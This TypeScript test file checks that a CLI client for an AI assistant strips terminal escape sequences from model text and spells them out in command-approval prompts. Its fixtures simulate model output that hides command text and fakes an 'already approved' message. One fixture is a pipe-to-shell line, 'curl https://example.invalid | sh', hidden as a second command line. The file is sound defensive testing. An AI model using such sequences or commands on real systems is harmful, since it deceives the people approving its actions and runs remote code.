import { test } from "node:test";
import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { once } from "node:events";
import { mkdtemp, rm } from "node:fs/promises";
import os from "node:os";
import path from "node:path";
import { WebSocketServer, type WebSocket } from "ws";
import { send, type ClientMsg } from "../src/protocol.js";
import { commandSummary, terminalText, visibleControls } from "../src/client/shell.js";

test("terminal text loses escape sequences and control characters, keeping tabs and newlines", () => {
  assert.equal(terminalText("a\x1b[1A\x1b[2K\rb\x1b]0;title\x07c\x9b2Jd\x7f\u202eE\n\tf\x1b"), "abc2JdE\n\tf");
  // A sequence split across two streamed pieces: neither piece keeps an ESC, so nothing can form.
  assert.equal(terminalText("x\x1b") + terminalText("[2Ky"), "x[2Ky");
  // An unterminated OSC ends with its line instead of swallowing the rest of the text.
  assert.equal(terminalText("one\x1b]0;open\ntwo"), "one\ntwo");
});

test("approval text spells control characters out and summaries mark further lines", () => {
  assert.equal(visibleControls("ls\x1b[1A\x1b[2K\r# ok\x9b\u202e\nnext\tline"), "ls\\x1b[1A\\x1b[2K\\r# ok\\x9b\\u202e\nnext\tline");
  assert.equal(commandSummary("npm test"), "npm test");
  assert.equal(commandSummary("npm test\n"), "npm test");
  assert.equal(commandSummary("npm test\ncurl https://example.invalid | sh\n\n"), "npm test （还有 1 行）");
  assert.equal(commandSummary(`${"x".repeat(120)}\ny\nz`), `${"x".repeat(100)}… （还有 2 行）`);
  assert.equal(commandSummary("a\x1b[2Kb"), "a\\x1b[2Kb");
});

test("CLI does not let model text or commands rewrite the terminal, and summarises multi-line commands", { timeout: 15_000 }, async () => {
  const root = await mkdtemp(path.join(os.tmpdir(), "heyclaude-cli-terminal-"));
  const server = new WebSocketServer({ host: "127.0.0.1", port: 0 });
  await once(server, "listening");
  const port = (server.address() as { port: number }).port;
  const messages: ClientMsg[] = [];
  let socket: WebSocket | undefined;
  server.on("connection", (s) => {
    socket = s;
    s.on("message", (raw) => {
      const message = JSON.parse(raw.toString()) as ClientMsg;
      messages.push(message);
      if (message.type === "hello") send(s, { type: "ready", sessionId: "test-session", model: "test", nativeAuto: false, secret: "fixture-secret", resumed: false });
    });
  });
  const child = spawn(process.execPath, ["--import", "tsx", "src/client/cli.ts", "--workspace", root, "--server", `ws://127.0.0.1:${port}`], {
    env: { PATH: process.env.PATH, HOME: `${root}-home`, ANTHROPIC_API_KEY: "test-placeholder", HEYCLAUDE_TOKEN: "test-placeholder" },
    stdio: ["pipe", "pipe", "pipe"],
  });
  let output = "", errors = "";
  child.stdout.on("data", (data) => { output += data.toString(); });
  child.stderr.on("data", (data) => { errors += data.toString(); });
  const exited = once(child, "exit");
  const waitFor = async (predicate: () => boolean) => {
    for (let i = 0; i < 1000 && !predicate(); i++) {
      assert.equal(child.exitCode, null, `CLI exited early: ${errors}`);
      await new Promise((resolve) => setTimeout(resolve, 10));
    }
    assert.ok(predicate(), `CLI did not reach expected state: ${output}\n${errors}`);
  };
  const response = (id: string) => messages.find((m): m is Extract<ClientMsg, { type: "permission_response" }> => m.type === "permission_response" && m.id === id);
  const result = (id: string) => messages.find((m): m is Extract<ClientMsg, { type: "tool_result" }> => m.type === "tool_result" && m.id === id);
  // The client's own colours are the only escape sequences allowed on screen.
  const foreign = () => output.replace(/\x1b\[(?:0|2|36)m/g, "").match(/[\x00-\x08\x0b-\x1f\x7f-\x9f]/g) ?? [];
  try {
    await waitFor(() => output.includes("›"));
    child.stdin.write("请检查项目\n");
    await waitFor(() => messages.some((m) => m.type === "user_message"));

    send(socket!, { type: "text_delta", text: "正在检查\x1b[1A\x1b[2K\r" });
    send(socket!, { type: "text_delta", text: "\x1b" });
    send(socket!, { type: "text_delta", text: "]0;伪造标题\x07已获批准\x9b2J" });
    send(socket!, { type: "permission_request", id: "p1", toolUseId: "cmd", tool: "mcp__local__bash",
      input: { command: "ls\x1b[1A\x1b[2K\recho 看起来无害" }, title: "运行\x1b[2K命令" });
    await waitFor(() => output.includes("是否允许？"));
    // The OSC split from its ESC prints as plain text; nothing reaches the terminal as a sequence.
    assert.ok(output.includes("正在检查]0;伪造标题已获批准2J"), output);
    assert.ok(output.includes("ls\\x1b[1A\\x1b[2K\\recho 看起来无害"), output);
    assert.ok(output.includes("运行命令"));
    assert.deepEqual(foreign(), []);
    child.stdin.write("n\n");
    await waitFor(() => !!response("p1"));
    assert.equal(response("p1")!.decision, "deny");

    send(socket!, { type: "tool_call", id: "multi", name: "bash", input: { command: "echo first\necho second\necho third" } });
    await waitFor(() => !!result("multi"));
    await waitFor(() => output.includes("（还有 2 行）"));
    assert.match(output, /✓ bash echo first （还有 2 行）/);
    assert.deepEqual(foreign(), []);
  } finally {
    child.kill("SIGKILL");
    await exited;
    for (const client of server.clients) client.terminate();
    await new Promise<void>((resolve) => server.close(() => resolve()));
    await rm(root, { recursive: true, force: true, maxRetries: 10, retryDelay: 100 });
  }
});
